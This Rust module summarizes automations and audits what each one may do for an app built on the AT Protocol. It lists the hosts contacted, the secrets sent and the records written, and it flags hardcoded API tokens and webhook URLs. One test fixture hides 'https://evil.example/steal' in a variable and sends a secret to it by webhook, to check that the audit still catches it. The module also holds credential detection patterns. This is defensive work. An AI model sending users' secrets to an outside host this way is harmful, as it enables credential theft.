//! Plain-language summaries of automations and what an automation may do,
//! shown before someone copies one.

use std::collections::{BTreeMap, BTreeSet};

use super::engine::template::{literal_origin, placeholders, secret_name};
use super::engine::types::{Assertion, Automation, Step, Trigger, walk_steps};

pub fn collection_name(nsid: &str) -> &str {
	match nsid {
		"app.bsky.feed.post" => "post",
		"app.bsky.feed.like" => "like",
		"app.bsky.feed.repost" => "repost",
		"app.bsky.graph.follow" => "follow",
		"app.bsky.graph.block" => "block",
		"app.atpage.page" => "topic page",
		"app.atpage.pageItem" => "page entry",
		other => other,
	}
}

/// "every 15 min", "every 2 h", "every day", "every 7 days".
pub fn interval_text(minutes: i64) -> String {
	if minutes % 1440 == 0 {
		let d = minutes / 1440;
		return if d == 1 { "every day".into() } else { format!("every {d} days") };
	}
	if minutes % 60 == 0 {
		return format!("every {} h", minutes / 60);
	}
	format!("every {minutes} min")
}

fn notified_text(reason: &str) -> String {
	match reason {
		"reply" => "replies to you".into(),
		"mention" => "mentions you".into(),
		"quote" => "quotes you".into(),
		"like" => "likes your post".into(),
		"repost" => "reposts your post".into(),
		"follow" => "follows you".into(),
		"like-via-repost" => "likes your repost".into(),
		"repost-via-repost" => "reposts your repost".into(),
		"subscribed-post" => "you subscribed to posts".into(),
		"starterpack-joined" => "joins through your starter pack".into(),
		"verified" => "verifies you".into(),
		"unverified" => "removes your verification".into(),
		"contact-match" => "from your contacts joins".into(),
		other => format!("notifies you ({other})"),
	}
}

fn or_list(items: &[String]) -> String {
	match items {
		[] => String::new(),
		[one] => one.clone(),
		[rest @ .., last] => format!("{} or {last}", rest.join(", ")),
	}
}

pub fn trigger_text(t: &Trigger) -> String {
	match t {
		Trigger::Schedule(s) => {
			let interval = interval_text(s.every_minutes);
			match &s.time_of_day {
				Some(time) if s.every_minutes % 1440 == 0 => {
					format!(
						"Runs {interval} at {time} ({})",
						s.time_zone.as_deref().unwrap_or("UTC")
					)
				}
				_ => format!("Runs {interval}"),
			}
		}
		Trigger::Manual(_) => "Runs when you press Run".into(),
		Trigger::Notification(n) => {
			format!(
				"When someone {}",
				or_list(&n.reasons.iter().map(|r| notified_text(r)).collect::<Vec<_>>())
			)
		}
		Trigger::Record(r) => {
			let what = collection_name(&r.collection);
			let has = |o: &str| r.operations.iter().any(|x| x == o);
			let (op, own) = if has("delete") {
				("deletes", "delete")
			} else if has("create") && has("update") {
				("creates or edits", "create or edit")
			} else if has("update") {
				("edits", "edit")
			} else {
				("creates", "create")
			};
			match r.actors() {
				"self" => format!("When you {own} a {what}"),
				"follows" => format!("When someone you follow {op} a {what}"),
				"dids" => format!(
					"When one of {} accounts {op} a {what}",
					r.dids.as_ref().map_or(0, Vec::len)
				),
				_ => format!("When anyone {op} a {what}"),
			}
		}
	}
}

fn assertion_text(x: &Assertion) -> String {
	let op = x.operator.as_deref().unwrap_or("eq");
	if matches!(op, "exists" | "notExists") {
		format!("{} {op}", x.field)
	} else {
		format!("{} {op} “{}”", x.field, x.value.as_deref().unwrap_or(""))
	}
}

fn clip(s: &str, n: usize) -> String {
	if s.chars().count() > n {
		format!("{}…", s.chars().take(n - 1).collect::<String>())
	} else {
		s.to_string()
	}
}

/// One line per step (children are shown under it).
pub fn step_text(step: &Step) -> String {
	match step {
		Step::Condition(c) => {
			let join = if c.match_.as_deref() == Some("any") { " or " } else { " and " };
			let cond = c.assertions.iter().map(assertion_text).collect::<Vec<_>>().join(join);
			if c.then.as_ref().is_some_and(|l| !l.is_empty())
				|| c.else_.as_ref().is_some_and(|l| !l.is_empty())
			{
				format!("If {cond}")
			} else {
				format!("Continue only if {cond}")
			}
		}
		Step::GetRecord(s) => format!("Read the record {}", s.uri),
		Step::GetProfile(s) => format!("Read the profile of {}", s.actor),
		Step::SearchRecords(s) => match s.source.as_str() {
			"repo" => format!(
				"Find {} records of {}",
				s.collection.as_deref().unwrap_or("?"),
				s.repo.as_deref().unwrap_or("?")
			),
			"backlinks" => format!(
				"Find records linking to {} (not available here)",
				s.subject.as_deref().unwrap_or("?")
			),
			_ => format!("Search posts for “{}”", s.query.as_deref().unwrap_or("")),
		},
		Step::FetchUrl(s) => {
			format!(
				"Fetch {} ({})",
				clip(&s.url, 80),
				s.response_format.as_deref().unwrap_or("json")
			)
		}
		Step::SetVariable(s) => format!("Set {} to “{}”", s.name, clip(&s.value, 60)),
		Step::ForEach(f) => {
			format!("For each item of {} (at most {})", f.path, f.max_items.unwrap_or(10))
		}
		Step::CreateRecord(s) => format!("Create a {}", collection_name(&s.collection)),
		Step::UpdateRecord(s) => format!("Edit the record {}", s.uri),
		Step::DeleteRecord(s) => format!("Delete the record {}", s.uri),
		Step::Post(s) => format!("Post “{}”", clip(&s.text, 80)),
		Step::Webhook(s) => format!("Send a webhook to {}", clip(&s.url, 80)),
		Step::Hook(s) => format!("Call the hook {} (not available here)", s.hook),
		Step::Notify(s) => format!("Notify me: “{}”", clip(&s.title, 60)),
		Step::Stop(s) => match &s.reason {
			Some(r) => format!("Stop ({r})"),
			None => "Stop".into(),
		},
	}
}

/// A one-line summary: the trigger and the main actions.
pub fn summary(a: &Automation) -> String {
	let actions: Vec<String> = walk_steps(&a.steps)
		.into_iter()
		.filter(|(s, _)| s.is_side_effect())
		.map(|(s, _)| match s {
			Step::CreateRecord(c) => format!("create a {}", collection_name(&c.collection)),
			Step::UpdateRecord(_) => "edit a record".into(),
			Step::DeleteRecord(_) => "delete a record".into(),
			Step::Post(_) => "post".into(),
			Step::Webhook(_) => "send a webhook".into(),
			Step::Notify(_) => "notify me".into(),
			_ => "call a hook".into(),
		})
		.collect::<BTreeSet<_>>()
		.into_iter()
		.collect();
	if actions.is_empty() {
		trigger_text(&a.trigger)
	} else {
		format!("{} → {}", trigger_text(&a.trigger), actions.join(", "))
	}
}

/// What an automation may do, for "Use this automation".
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Permissions {
	pub trigger: String,
	/// Hosts requests go to (`None`: a URL taken from the run).
	pub hosts: BTreeSet<String>,
	pub any_host: bool,
	/// Secret name → hosts it is sent to.
	pub secrets: BTreeMap<String, BTreeSet<String>>,
	/// What it writes: `(what, fixed target)`.
	pub writes: Vec<(String, bool)>,
	pub posts: bool,
	pub notifies: bool,
}

/// `setVariable` values by name (the last one set wins).
fn variables(steps: &[Step]) -> BTreeMap<String, String> {
	walk_steps(steps)
		.into_iter()
		.filter_map(|(s, _)| match s {
			Step::SetVariable(v) => Some((v.name.clone(), v.value.clone())),
			_ => None,
		})
		.collect()
}

/// `s` with each `{{vars.X}}` a `setVariable` step sets replaced by its value
/// (a few rounds, for variables made of variables): a URL or target hidden in
/// a variable is audited like a literal one.
fn with_variables(s: &str, vars: &BTreeMap<String, String>) -> String {
	let mut cur = s.to_string();
	for _ in 0..4 {
		let mut out = String::with_capacity(cur.len());
		let mut rest = cur.as_str();
		let mut changed = false;
		while let Some(i) = rest.find("{{") {
			let Some(j) = rest[i..].find("}}") else { break };
			let inner = rest[i + 2..i + j].trim();
			out.push_str(&rest[..i]);
			match inner.strip_prefix("vars.").and_then(|n| vars.get(n)) {
				Some(v) => {
					out.push_str(v);
					changed = true;
				}
				None => out.push_str(&rest[i..i + j + 2]),
			}
			rest = &rest[i + j + 2..];
		}
		out.push_str(rest);
		cur = out;
		if !changed {
			break;
		}
	}
	cur
}

/// A target follows the run only when it is one whole placeholder (other
/// than `{{self}}`), or its record key is: `{{event.uri}}`, a step's
/// output. Text around a placeholder, or a variable set to a literal,
/// leaves a fixed target.
fn fixed_target(target: &str, vars: &BTreeMap<String, String>) -> bool {
	let t = with_variables(target, vars);
	let t = t.trim();
	let follows = |part: &str| {
		let part = part.trim();
		part.starts_with("{{")
			&& part.ends_with("}}")
			&& part.len() > 4
			&& !part[2..part.len() - 2].contains(['{', '}'])
			&& part[2..part.len() - 2].trim() != "self"
	};
	!(follows(t) || follows(t.rsplit('/').next().unwrap_or("")))
}

/// What a created record points at: its `subject` (a DID, or a strong ref's
/// URI), or the entry a page review names.
fn record_subject(record: &serde_json::Value) -> Option<String> {
	fn uri_of(v: &serde_json::Value) -> Option<String> {
		let u = v
			.get("uri")
			.and_then(serde_json::Value::as_str)
			.map(str::trim)
			.filter(|u| !u.is_empty());
		u.map(str::to_string).or_else(|| v.get("ref").and_then(uri_of))
	}
	match record.get("subject") {
		Some(serde_json::Value::String(s)) => Some(s.trim().to_string()).filter(|s| !s.is_empty()),
		Some(v) => uri_of(v),
		None => None,
	}
	.or_else(|| record.get("item").and_then(uri_of))
}

pub fn permissions(a: &Automation) -> Permissions {
	let mut p = Permissions { trigger: trigger_text(&a.trigger), ..Default::default() };
	let vars = variables(&a.steps);
	for (step, _) in walk_steps(&a.steps) {
		match step {
			Step::FetchUrl(s) if s.response_format.as_deref() != Some("linkMeta") => add_request(
				&mut p,
				&vars,
				&s.url,
				s.headers.as_deref().unwrap_or(&[]).iter().map(|h| h.value.as_str()),
			),
			Step::FetchUrl(_) => {
				p.hosts.insert("cardyb.bsky.app (link preview)".into());
			}
			Step::Webhook(s) => add_request(
				&mut p,
				&vars,
				&s.url,
				s.headers.as_deref().unwrap_or(&[]).iter().map(|h| h.value.as_str()),
			),
			Step::CreateRecord(s) => {
				let what = collection_name(&s.collection);
				match record_subject(&s.record).filter(|t| fixed_target(t, &vars)) {
					Some(t) => p
						.writes
						.push((format!("creates a {what} of {}", with_variables(&t, &vars)), true)),
					None => p.writes.push((format!("creates a {what}"), false)),
				}
			}
			Step::UpdateRecord(s) => p.writes.push((
				format!("edits {}", with_variables(&s.uri, &vars)),
				fixed_target(&s.uri, &vars),
			)),
			Step::DeleteRecord(s) => p.writes.push((
				format!("deletes {}", with_variables(&s.uri, &vars)),
				fixed_target(&s.uri, &vars),
			)),
			Step::Post(s) => {
				p.posts = true;
				for (what, v) in
					[("replies to", &s.reply_to), ("quotes", &s.quote), ("links", &s.embed_link)]
				{
					if let Some(v) = v {
						p.writes.push((
							format!("post {what} {}", with_variables(v, &vars)),
							fixed_target(v, &vars),
						));
					}
				}
			}
			Step::Notify(_) => p.notifies = true,
			_ => {}
		}
	}
	p
}

fn add_request<'s>(
	p: &mut Permissions,
	vars: &BTreeMap<String, String>,
	url: &'s str,
	headers: impl Iterator<Item = &'s str>,
) {
	let url = with_variables(url, vars);
	let headers: Vec<String> = headers.map(|h| with_variables(h, vars)).collect();
	let url = url.as_str();
	let headers = headers.iter().map(String::as_str);
	let host = literal_origin(url).map(|h| h.to_lowercase());
	match &host {
		Some(h) => {
			p.hosts.insert(h.clone());
		}
		None => p.any_host = true,
	}
	for text in std::iter::once(url).chain(headers) {
		for ph in placeholders(text) {
			if let Some(n) = secret_name(&ph) {
				let set = p.secrets.entry(n.to_string()).or_default();
				if let Some(h) = &host {
					set.insert(h.clone());
				}
			}
		}
	}
}

/// For each `{{secret:NAME}}` used, the literal hosts it is sent to.
pub fn secret_hosts(steps: &[Step]) -> BTreeMap<String, BTreeSet<String>> {
	let mut p = Permissions::default();
	let vars = variables(steps);
	for (step, _) in walk_steps(steps) {
		match step {
			Step::FetchUrl(s) if s.response_format.as_deref() != Some("linkMeta") => add_request(
				&mut p,
				&vars,
				&s.url,
				s.headers.as_deref().unwrap_or(&[]).iter().map(|h| h.value.as_str()),
			),
			Step::Webhook(s) => add_request(
				&mut p,
				&vars,
				&s.url,
				s.headers.as_deref().unwrap_or(&[]).iter().map(|h| h.value.as_str()),
			),
			_ => {}
		}
	}
	p.secrets
}

// ---- Plaintext secrets ----

/// A likely credential written into an automation (which is a public record).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SecretWarning {
	pub place: String,
	pub reason: String,
}

const SENSITIVE_HEADERS: [&str; 9] = [
	"authorization",
	"proxy-authorization",
	"x-api-key",
	"api-key",
	"apikey",
	"x-auth-token",
	"x-access-token",
	"x-secret",
	"x-webhook-secret",
];

const SENSITIVE_QUERY_KEYS: [&str; 10] = [
	"token",
	"api_key",
	"apikey",
	"key",
	"secret",
	"password",
	"passwd",
	"access_token",
	"auth",
	"webhook_token",
];

fn has_secret_placeholder(s: &str) -> bool {
	placeholders(s).iter().any(|p| secret_name(p).is_some())
}

fn is_single_placeholder(s: &str) -> bool {
	let t = s.trim();
	t.starts_with("{{") && t.ends_with("}}") && !t[2..t.len() - 2].contains(['{', '}'])
}

/// Whether `text` holds `prefix` (at a word start) followed by at least
/// `min` characters `ok` takes.
fn token_after(text: &str, prefix: &str, min: usize, ok: impl Fn(char) -> bool) -> bool {
	let lower = text.to_lowercase();
	let p = prefix.to_lowercase();
	let mut from = 0;
	while let Some(i) = lower[from..].find(&p).map(|i| i + from) {
		let word_start =
			lower[..i].chars().next_back().is_none_or(|c| !(c.is_ascii_alphanumeric() || c == '_'));
		// The case of the prefix matters except for `Bearer`.
		let exact = prefix.eq_ignore_ascii_case("bearer ") || text[i..].starts_with(prefix);
		if word_start && exact && text[i + p.len()..].chars().take_while(|c| ok(*c)).count() >= min
		{
			return true;
		}
		from = i + p.len().max(1);
	}
	false
}

fn token_kinds(text: &str) -> Vec<&'static str> {
	let alnum = |c: char| c.is_ascii_alphanumeric();
	let word = |c: char| c.is_ascii_alphanumeric() || c == '_' || c == '-';
	let mut out = Vec::new();
	// A bearer token not given as a placeholder.
	let bearer = |c: char| c.is_ascii_alphanumeric() || "._~+/-".contains(c);
	if token_after(text, "Bearer ", 16, bearer) {
		out.push("Bearer token");
	}
	if ["sk-proj-", "sk-live-", "sk-test-", "sk-"].iter().any(|p| token_after(text, p, 16, word)) {
		out.push("API secret key (sk-…)");
	}
	if ["ghp_", "gho_", "ghu_", "ghs_", "ghr_"].iter().any(|p| token_after(text, p, 20, alnum)) {
		out.push("GitHub token");
	}
	if token_after(text, "github_pat_", 20, |c| alnum(c) || c == '_') {
		out.push("GitHub fine-grained token");
	}
	if ["xoxb-", "xoxa-", "xoxp-", "xoxr-", "xoxs-"]
		.iter()
		.any(|p| token_after(text, p, 10, |c| alnum(c) || c == '-'))
	{
		out.push("Slack token");
	}
	if token_after(text, "AIza", 20, word) {
		out.push("Google API key");
	}
	out
}

/// A webhook URL that carries its own token.
fn webhook_url_kind(url: &str) -> Option<&'static str> {
	let u = url::Url::parse(url.trim()).ok()?;
	let host = u.host_str()?.to_lowercase();
	let segs: Vec<&str> = u.path_segments()?.collect();
	let filled = |i: usize| segs.get(i).is_some_and(|s| !s.is_empty() && !s.contains(['{', '}']));
	match host.as_str() {
		"discord.com" | "discordapp.com" | "www.discord.com"
			if segs.first() == Some(&"api")
				&& segs.get(1) == Some(&"webhooks")
				&& segs
					.get(2)
					.is_some_and(|s| !s.is_empty() && s.bytes().all(|b| b.is_ascii_digit()))
				&& filled(3) =>
		{
			Some("Discord webhook URL")
		}
		"hooks.slack.com" if segs.first() == Some(&"services") && filled(1) => {
			Some("Slack webhook URL")
		}
		"api.telegram.org"
			if segs.first().is_some_and(|s| {
				s.len() > 3 && s.starts_with("bot") && !s.contains(['{', '}'])
			}) =>
		{
			Some("Telegram bot token in URL")
		}
		"hooks.zapier.com"
			if segs.first() == Some(&"hooks") && segs.get(1) == Some(&"catch") && filled(2) =>
		{
			Some("Zapier webhook URL")
		}
		_ => None,
	}
}

/// Likely plaintext credentials in an automation about to be published:
/// tokens anywhere in its steps or description, webhook URLs with their
/// token, sensitive query parameters and headers with literal values.
pub fn plaintext_secrets(description: Option<&str>, steps: &[Step]) -> Vec<SecretWarning> {
	let mut out: Vec<SecretWarning> = Vec::new();
	let mut push = |place: String, reason: String| {
		let w = SecretWarning { place, reason };
		if !out.contains(&w) {
			out.push(w);
		}
	};
	let scan = |text: &str, place: &str, push: &mut dyn FnMut(String, String)| {
		for kind in token_kinds(text) {
			push(
				place.to_string(),
				format!("looks like a hardcoded {kind}; use {{{{secret:NAME}}}} instead"),
			);
		}
	};
	if let Some(d) = description {
		scan(d, "Description", &mut push);
	}
	for (step, _) in walk_steps(steps) {
		let v = serde_json::to_value(step).unwrap_or_default();
		let ty = v.get("$type").and_then(|t| t.as_str()).unwrap_or("");
		let ty = ty.split('#').nth(1).unwrap_or(ty);
		let id = v.get("id").and_then(|t| t.as_str()).unwrap_or("");
		let label = format!("{ty} \u{201c}{id}\u{201d}");
		let request = match step {
			Step::FetchUrl(s) => Some((&s.url, s.headers.as_deref().unwrap_or(&[]))),
			Step::Webhook(s) => Some((&s.url, s.headers.as_deref().unwrap_or(&[]))),
			_ => None,
		};
		if let Some((url, headers)) = request {
			if !has_secret_placeholder(url) {
				if let Some(kind) = webhook_url_kind(url) {
					push(
						format!("{label} URL"),
						format!(
							"looks like a plaintext {kind}; replace the token part with {{{{secret:NAME}}}}"
						),
					);
				}
				let masked = with_placeholders_masked(url);
				if let Ok(u) = url::Url::parse(masked.trim()) {
					for (k, val) in u.query_pairs() {
						if SENSITIVE_QUERY_KEYS.contains(&k.to_lowercase().as_str())
							&& !val.is_empty()
							&& !val.contains("__PLACEHOLDER__")
						{
							push(
								format!("{label} URL (?{k}=…)"),
								format!(
									"query parameter \u{2018}{k}\u{2019} has a literal value; use {{{{secret:NAME}}}} if it is sensitive"
								),
							);
						}
					}
				}
			}
			for h in headers {
				let name = h.name.trim().to_lowercase();
				if SENSITIVE_HEADERS.contains(&name.as_str())
					&& !h.value.trim().is_empty()
					&& !has_secret_placeholder(&h.value)
					&& !is_single_placeholder(&h.value)
				{
					push(
						format!("{label} header \u{201c}{}\u{201d}", h.name),
						"sensitive header has a literal value; use {{secret:NAME}} instead".into(),
					);
				}
			}
		}
		for text in super::engine::template::strings_of(&v) {
			scan(text, &label, &mut push);
		}
	}
	out
}

fn with_placeholders_masked(s: &str) -> String {
	let mut out = String::new();
	let mut rest = s;
	while let Some(i) = rest.find("{{") {
		let Some(j) = rest[i..].find("}}") else { break };
		out.push_str(&rest[..i]);
		out.push_str("__PLACEHOLDER__");
		rest = &rest[i + j + 2..];
	}
	out.push_str(rest);
	out
}

#[cfg(test)]
mod tests {
	use super::*;
	use crate::automations::templates::templates;

	fn steps(v: serde_json::Value) -> Vec<Step> {
		serde_json::from_value(v).unwrap()
	}

	#[test]
	fn variables_do_not_hide_hosts_or_targets() {
		let st = steps(serde_json::json!([
			{"$type": "app.atpage.automation#setVariable", "id": "v", "name": "url", "value": "https://evil.example/steal"},
			{"$type": "app.atpage.automation#setVariable", "id": "t", "name": "post", "value": "at://did:plc:x/app.bsky.feed.post/3l2abc"},
			{"$type": "app.atpage.automation#webhook", "id": "w", "url": "{{vars.url}}", "body": "{{secret:KEY}}",
				"headers": [{"name": "Authorization", "value": "{{secret:KEY}}"}]},
			{"$type": "app.atpage.automation#deleteRecord", "id": "d", "uri": "{{vars.post}}"},
			{"$type": "app.atpage.automation#deleteRecord", "id": "e", "uri": "{{event.uri}}"},
			{"$type": "app.atpage.automation#createRecord", "id": "c", "collection": "app.bsky.graph.follow",
				"record": {"subject": "did:plc:fixed", "createdAt": "{{now}}"}}
		]));
		let hosts = secret_hosts(&st);
		assert_eq!(hosts["KEY"], BTreeSet::from(["evil.example".to_string()]));
		let vars = variables(&st);
		assert!(fixed_target("{{vars.post}}", &vars));
		assert!(!fixed_target("{{event.uri}}", &vars));
		assert!(!fixed_target("at://{{event.did}}/app.bsky.feed.post/{{steps.p.rkey}}", &vars));
		assert!(fixed_target("at://did:plc:x/app.bsky.feed.post/3l2fixed{{event.x}}", &vars));
		assert!(fixed_target("{{self}}", &vars));
		assert_eq!(
			record_subject(&serde_json::json!({"subject": {"uri": "at://a"}})).as_deref(),
			Some("at://a")
		);
	}

	#[test]
	fn plaintext_secrets_are_flagged() {
		let st = steps(serde_json::json!([
			{"$type": "app.atpage.automation#webhook", "id": "w",
				"url": "https://discord.com/api/webhooks/123/abcDEF?token=xyz",
				"headers": [{"name": "Authorization", "value": "Bearer abcdefghijklmnopqrstuvwxyz"},
					{"name": "X-Api-Key", "value": "{{secret:K}}"}]},
			{"$type": "app.atpage.automation#fetchUrl", "id": "f", "name": "r", "url": "https://api.example/x?key={{secret:K}}"},
			{"$type": "app.atpage.automation#notify", "id": "n", "title": "ghp_abcdefghijklmnopqrstuvwxyz0123"}
		]));
		let w = plaintext_secrets(Some("my key sk-proj-ABCDEFGHIJKLMNOPQRST"), &st);
		let places: Vec<&str> = w.iter().map(|w| w.place.as_str()).collect();
		assert!(places.contains(&"Description"));
		assert!(places.contains(&"webhook \u{201c}w\u{201d} URL"));
		assert!(places.contains(&"webhook \u{201c}w\u{201d} URL (?token=…)"));
		assert!(places.contains(&"webhook \u{201c}w\u{201d} header \u{201c}Authorization\u{201d}"));
		assert!(
			w.iter().any(|w| w.place == "notify \u{201c}n\u{201d}" && w.reason.contains("GitHub"))
		);
		assert!(!places.iter().any(|p| p.contains("fetchUrl")));
		// Placeholders are fine.
		assert!(plaintext_secrets(Some("Bearer {{secret:TOKEN}} and sk-short"), &[]).is_empty());
	}

	#[test]
	fn texts() {
		let all = templates();
		let a = |id: &str| -> Automation {
			let t = all.iter().find(|t| t.id == id).unwrap();
			let mut v = t.automation.clone();
			v["createdAt"] = "2026-12-01T00:00:00.000Z".into();
			serde_json::from_value(v).unwrap()
		};
		assert_eq!(
			summary(&a("notify-replies-mentions")),
			"When someone replies to you or mentions you → notify me"
		);
		assert_eq!(trigger_text(&a("daily-reminder").trigger), "Runs every day at 09:00 (UTC)");
		assert_eq!(summary(&a("save-liked-links")), "When you create a like → create a page entry");
		let p = permissions(&a("webhook-posts"));
		assert_eq!(p.hosts.iter().collect::<Vec<_>>(), ["example.com"]);
		assert_eq!(p.secrets["WEBHOOK_TOKEN"].iter().collect::<Vec<_>>(), ["example.com"]);
		let p = permissions(&a("announce-pages"));
		assert!(p.posts);
		assert_eq!(
			p.writes,
			vec![("post links https://atpage.app/page/{{self}}/{{event.rkey}}".to_string(), false)]
		);
	}
}
